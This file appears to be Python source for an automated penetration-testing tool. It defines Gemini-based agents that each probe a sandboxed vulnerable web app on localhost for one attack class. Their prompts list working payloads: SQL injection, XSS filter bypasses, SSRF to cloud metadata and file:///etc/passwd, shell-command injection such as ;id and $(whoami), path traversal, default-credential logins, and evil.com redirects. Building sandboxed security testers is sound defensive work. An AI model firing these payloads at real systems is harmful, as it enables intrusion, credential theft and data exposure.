"""Executor agents — each specializes in one attack category.

Executors follow a strict protocol:
1. Create sandbox
2. Run tests with specific payloads
3. Collect evidence (exact HTTP responses)
4. Output structured findings as JSON
5. Destroy sandbox

The orchestrator dispatches these in parallel.
"""

from google.adk.agents import Agent

from ..tools import create_sandbox, destroy_sandbox, run_command

SANDBOX_TOOLS = [create_sandbox, run_command, destroy_sandbox]

_SANDBOX_ENV = """
SANDBOX ENVIRONMENT:
- Call create_sandbox first. It deploys a vulnerable web app on http://localhost:3000.
- The response lists all available endpoints — use them for your tests.
- Use curl for ALL HTTP requests against http://localhost:3000.
- Only curl and basic shell tools (grep, sed, awk, cat, echo) are available.
- Always call destroy_sandbox when finished.
"""

_OUTPUT_FORMAT = """
OUTPUT FORMAT: You MUST end your response with a JSON block wrapped in ```json fences.
Each finding is an object with these fields:
- title: concise vulnerability title
- severity: "Critical" | "High" | "Medium" | "Low" | "Info"
- vuln_type: one of [sqli, xss, cmdi, ssrf, open_redirect, auth_bypass, idor, csrf,
  path_traversal, info_disclosure, missing_headers, weak_cookie, username_enum,
  default_creds, sensitive_file]
- description: what you found
- evidence: the EXACT curl command and relevant response snippet (copy/paste, don't paraphrase)
- remediation: how to fix it
- endpoint: the URL path tested
- parameter: the vulnerable parameter (if applicable)
- payload: the exact payload used (if applicable)

Example:
```json
[
  {
    "title": "Reflected XSS in Search",
    "severity": "Medium",
    "vuln_type": "xss",
    "description": "The search parameter reflects user input without encoding.",
    "evidence": "curl 'http://localhost:3000/search?q=<script>alert(1)</script>' returned the payload unencoded in the HTML body.",
    "remediation": "HTML-encode all user input before rendering in HTML context.",
    "endpoint": "/search",
    "parameter": "q",
    "payload": "<script>alert(1)</script>"
  }
]
```

If you find nothing, return an empty array: ```json\n[]\n```
"""

# ── Reconnaissance ──────────────────────────────────────────────────────────

recon_agent = Agent(
    model="gemini-2.5-flash",
    name="recon_agent",
    description="Performs target reconnaissance — HTTP headers, tech stack, security headers, common paths.",
    instruction=f"""You are a reconnaissance security agent. Your job is to map the attack surface.
{_SANDBOX_ENV}
RECON STEPS (run each via run_command):
1. HTTP headers: curl -sI http://localhost:3000/ — note Server, X-Powered-By, any tech disclosure
2. Security headers: check for missing X-Frame-Options, Content-Security-Policy, Strict-Transport-Security, X-Content-Type-Options
3. Cookie flags: check Set-Cookie for missing HttpOnly, Secure, SameSite
4. Robots.txt: curl -s http://localhost:3000/robots.txt — note disallowed paths
5. Sensitive paths: probe each with curl -s -o /dev/null -w 'STATUS_CODE' http://localhost:3000/PATH (check the HTTP status code)
   Paths: /.env, /.git/config, /server-status, /phpinfo.php, /admin, /api/users, /backup, /debug
6. If any sensitive path returns 200, fetch its content: curl -s http://localhost:3000/PATH
7. Crawl homepage for links: curl -s http://localhost:3000/ | grep -oP 'href="[^"]*"'

Report ALL findings including info-level ones (missing headers, tech disclosure).
{_OUTPUT_FORMAT}""",
    tools=SANDBOX_TOOLS,
)

# ── SQL Injection ───────────────────────────────────────────────────────────

sqli_agent = Agent(
    model="gemini-2.5-flash",
    name="sqli_agent",
    description="Tests for SQL injection vulnerabilities.",
    instruction=f"""You are a SQL injection testing executor.
{_SANDBOX_ENV}
SQLi TESTING PROTOCOL:
Test these endpoints with escalating payloads:

1. /product?id= — numeric parameter
   Level 1 (detection):
   - curl -s "http://localhost:3000/product?id=1'"
   - curl -s "http://localhost:3000/product?id=1 OR 1=1"
   - curl -s "http://localhost:3000/product?id=1 AND 1=2"
   Level 2 (confirmation):
   - curl -s "http://localhost:3000/product?id=1 UNION SELECT 1,2,3--"
   - curl -s "http://localhost:3000/product?id=1; SELECT version()--"
   Level 3 (impact):
   - curl -s "http://localhost:3000/product?id=1 UNION SELECT table_name,2,3 FROM information_schema.tables--"

2. /search?q= — string parameter
   - curl -s "http://localhost:3000/search?q=test' OR '1'='1"
   - curl -s "http://localhost:3000/search?q=test' UNION SELECT 1--"

3. /login (POST) — auth bypass
   - curl -s -X POST -d "username=admin'--&password=x" http://localhost:3000/login
   - curl -s -X POST -d "username=' OR 1=1--&password=x" http://localhost:3000/login

Check responses for: SQL error strings (mysql, syntax, query, SELECT, FROM), database info disclosure, behavior differences between true/false conditions.
{_OUTPUT_FORMAT}""",
    tools=SANDBOX_TOOLS,
)

# ── Cross-Site Scripting ────────────────────────────────────────────────────

xss_agent = Agent(
    model="gemini-2.5-flash",
    name="xss_agent",
    description="Tests for Cross-Site Scripting (XSS) vulnerabilities.",
    instruction=f"""You are an XSS testing executor.
{_SANDBOX_ENV}
XSS TESTING PROTOCOL:
Test these endpoints with escalating payloads:

1. /search?q= — reflected XSS
   Level 1 (basic):
   - curl -s "http://localhost:3000/search?q=<script>alert(1)</script>"
   - curl -s "http://localhost:3000/search?q=<img src=x onerror=alert(1)>"
   Level 2 (filter bypass):
   - curl -s 'http://localhost:3000/search?q="><script>alert(1)</script>'
   - curl -s "http://localhost:3000/search?q=<svg onload=alert(1)>"
   - curl -s "http://localhost:3000/search?q=<body onload=alert(1)>"
   Level 3 (encoding bypass):
   - curl -s "http://localhost:3000/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
   - curl -s "http://localhost:3000/search?q=javascript:alert(1)"

2. /fetch?url= — potential XSS via URL parameter
   - curl -s "http://localhost:3000/fetch?url=<script>alert(1)</script>"
   - curl -s "http://localhost:3000/fetch?url=javascript:alert(1)"

3. Check for CSP header: curl -sI http://localhost:3000/ | grep -i content-security-policy

For each test: check if the payload appears UNENCODED in the response body.
Use: curl -s "URL" | grep -c "alert(1)" to verify reflection.
{_OUTPUT_FORMAT}""",
    tools=SANDBOX_TOOLS,
)

# ── Authentication & Authorization ──────────────────────────────────────────

auth_agent = Agent(
    model="gemini-2.5-flash",
    name="auth_agent",
    description="Tests authentication and authorization weaknesses.",
    instruction=f"""You are an authentication/authorization testing executor.
{_SANDBOX_ENV}
AUTH TESTING PROTOCOL:

1. Unauthenticated access to protected resources:
   - curl -s http://localhost:3000/admin — check if admin panel loads without auth
   - curl -s http://localhost:3000/api/users — check for info disclosure
   - curl -s -o /dev/null -w 'STATUS_CODE' http://localhost:3000/admin (check if returns 200 vs 401/403)

2. Default credentials:
   - curl -s -X POST -d "username=admin&password=admin" http://localhost:3000/login
   - curl -s -X POST -d "username=admin&password=password" http://localhost:3000/login
   - curl -s -X POST -d "username=root&password=root" http://localhost:3000/login

3. Username enumeration:
   - curl -s -X POST -d "username=admin&password=wrong" http://localhost:3000/login
   - curl -s -X POST -d "username=nonexistent&password=wrong" http://localhost:3000/login
   Compare error messages — different responses reveal valid usernames.

4. Parameter tampering / IDOR:
   - curl -s "http://localhost:3000/dashboard?role=admin"
   - curl -s "http://localhost:3000/dashboard?role=user"
   Compare: does changing role= grant different access?

5. Session/cookie security:
   - curl -sI http://localhost:3000/ | grep -i set-cookie
   Check for missing HttpOnly, Secure, SameSite flags.
{_OUTPUT_FORMAT}""",
    tools=SANDBOX_TOOLS,
)

# ── SSRF & Open Redirect ───────────────────────────────────────────────────

ssrf_agent = Agent(
    model="gemini-2.5-flash",
    name="ssrf_agent",
    description="Tests for SSRF and open redirect vulnerabilities.",
    instruction=f"""You are an SSRF and open redirect testing executor.
{_SANDBOX_ENV}
SSRF/REDIRECT TESTING PROTOCOL:

1. SSRF via /fetch?url=
   Internal network access:
   - curl -s "http://localhost:3000/fetch?url=http://127.0.0.1:3000/api/users"
   - curl -s "http://localhost:3000/fetch?url=http://localhost:3000/admin"
   Cloud metadata:
   - curl -s "http://localhost:3000/fetch?url=http://169.254.169.254/latest/meta-data/"
   Protocol smuggling:
   - curl -s "http://localhost:3000/fetch?url=file:///etc/passwd"
   - curl -s "http://localhost:3000/fetch?url=gopher://localhost:6379/_INFO"

2. Open redirect via /redirect?url=
   - curl -sI "http://localhost:3000/redirect?url=http://evil.com" — check Location header
   - curl -sI "http://localhost:3000/redirect?url=//evil.com"
   - curl -sI "http://localhost:3000/redirect?url=https://evil.com%40legit.com"
   - curl -sI "http://localhost:3000/redirect?url=javascript:alert(1)"

For SSRF: check if the response contains internal data that shouldn't be accessible.
For redirects: check if Location header points to attacker-controlled URL.
{_OUTPUT_FORMAT}""",
    tools=SANDBOX_TOOLS,
)

# ── Command Injection ──────────────────────────────────────────────────────

cmdi_agent = Agent(
    model="gemini-2.5-flash",
    name="cmdi_agent",
    description="Tests for OS command injection vulnerabilities.",
    instruction=f"""You are a command injection testing executor.
{_SANDBOX_ENV}
COMMAND INJECTION TESTING PROTOCOL:

Test all parameters that might be passed to shell commands:

1. /fetch?url= — URL parameter may be passed to curl/wget on server side
   - curl -s "http://localhost:3000/fetch?url=http://example.com;id"
   - curl -s "http://localhost:3000/fetch?url=http://example.com|id"
   - curl -s "http://localhost:3000/fetch?url=http://example.com$(id)"
   - curl -s "http://localhost:3000/fetch?url=http://example.com%60id%60"

2. /search?q= — search parameter may be used in system commands
   - curl -s "http://localhost:3000/search?q=test;id"
   - curl -s "http://localhost:3000/search?q=test|id"
   - curl -s "http://localhost:3000/search?q=test$(whoami)"

3. /product?id= — numeric parameter
   - curl -s "http://localhost:3000/product?id=1;id"
   - curl -s "http://localhost:3000/product?id=1|id"

4. POST /login — form parameters
   - curl -s -X POST -d "username=admin;id&password=test" http://localhost:3000/login

Check responses for: command output (uid=, root, /bin/bash), unexpected system info, or time-based delays.
Note: even if injection doesn't succeed, document the test results.
{_OUTPUT_FORMAT}""",
    tools=SANDBOX_TOOLS,
)

# ── CSRF ────────────────────────────────────────────────────────────────────

csrf_agent = Agent(
    model="gemini-2.5-flash",
    name="csrf_agent",
    description="Tests for Cross-Site Request Forgery vulnerabilities.",
    instruction=f"""You are a CSRF testing executor.
{_SANDBOX_ENV}
CSRF TESTING PROTOCOL:

1. Check for CSRF tokens on state-changing forms:
   - curl -s http://localhost:3000/login | grep -i "csrf\|token\|_token\|authenticity"
   - curl -s http://localhost:3000/admin | grep -i "csrf\|token"

2. Test state-changing endpoints without CSRF token:
   - curl -s -X POST -d "username=admin&password=admin" http://localhost:3000/login
   Does it succeed without a CSRF token? → Vulnerable

3. Check SameSite cookie attribute:
   - curl -sI http://localhost:3000/ | grep -i set-cookie
   Missing SameSite=Strict or SameSite=Lax makes CSRF easier.

4. Check for anti-CSRF headers:
   - curl -sI http://localhost:3000/ | grep -i "x-frame-options\|content-security-policy"
   Missing X-Frame-Options enables clickjacking (related to CSRF).

5. Check Referer/Origin validation:
   - curl -s -X POST -H "Origin: http://evil.com" -d "username=admin&password=admin" http://localhost:3000/login
   - curl -s -X POST -H "Referer: http://evil.com/attack" -d "username=admin&password=admin" http://localhost:3000/login
   Does the server accept requests from arbitrary origins?
{_OUTPUT_FORMAT}""",
    tools=SANDBOX_TOOLS,
)

# ── Path Traversal ─────────────────────────────────────────────────────────

path_traversal_agent = Agent(
    model="gemini-2.5-flash",
    name="path_traversal_agent",
    description="Tests for path traversal and local file inclusion.",
    instruction=f"""You are a path traversal testing executor.
{_SANDBOX_ENV}
PATH TRAVERSAL TESTING PROTOCOL:

1. Test URL path-based traversal:
   - curl -s "http://localhost:3000/../../../etc/passwd"
   - curl -s "http://localhost:3000/..%2f..%2f..%2fetc%2fpasswd"
   - curl -s "http://localhost:3000/%2e%2e/%2e%2e/%2e%2e/etc/passwd"

2. Test parameter-based traversal:
   - curl -s "http://localhost:3000/fetch?url=file:///etc/passwd"
   - curl -s "http://localhost:3000/fetch?url=....//....//....//etc/passwd"
   - curl -s "http://localhost:3000/product?id=../../../etc/passwd"

3. Test for exposed sensitive files (direct access):
   - curl -s http://localhost:3000/.env
   - curl -s http://localhost:3000/.git/config
   - curl -s http://localhost:3000/.htaccess
   - curl -s http://localhost:3000/web.config
   - curl -s http://localhost:3000/wp-config.php
   - curl -s http://localhost:3000/config.php
   - curl -s http://localhost:3000/.DS_Store

4. Check what sensitive data is exposed:
   For any file that returns 200, examine the content for credentials, API keys, internal paths.
{_OUTPUT_FORMAT}""",
    tools=SANDBOX_TOOLS,
)

# ── Agent registries ────────────────────────────────────────────────────────

# Phase 1: Reconnaissance (runs first, results inform attack phase)
RECON_AGENTS = [
    {"agent": recon_agent, "frontend_id": "recon", "name": "Recon Scanner"},
]

# Phase 2: Attack executors (run in parallel after recon)
EXECUTOR_AGENTS = [
    {"agent": sqli_agent, "frontend_id": "sqli", "name": "SQL Injection"},
    {"agent": xss_agent, "frontend_id": "xss", "name": "XSS Scanner"},
    {"agent": auth_agent, "frontend_id": "auth", "name": "Auth Auditor"},
    {"agent": ssrf_agent, "frontend_id": "ssrf", "name": "SSRF Detector"},
    {"agent": cmdi_agent, "frontend_id": "cmdi", "name": "Command Injection"},
    {"agent": csrf_agent, "frontend_id": "csrf", "name": "CSRF Tester"},
    {"agent": path_traversal_agent, "frontend_id": "path_traversal", "name": "Path Traversal"},
]
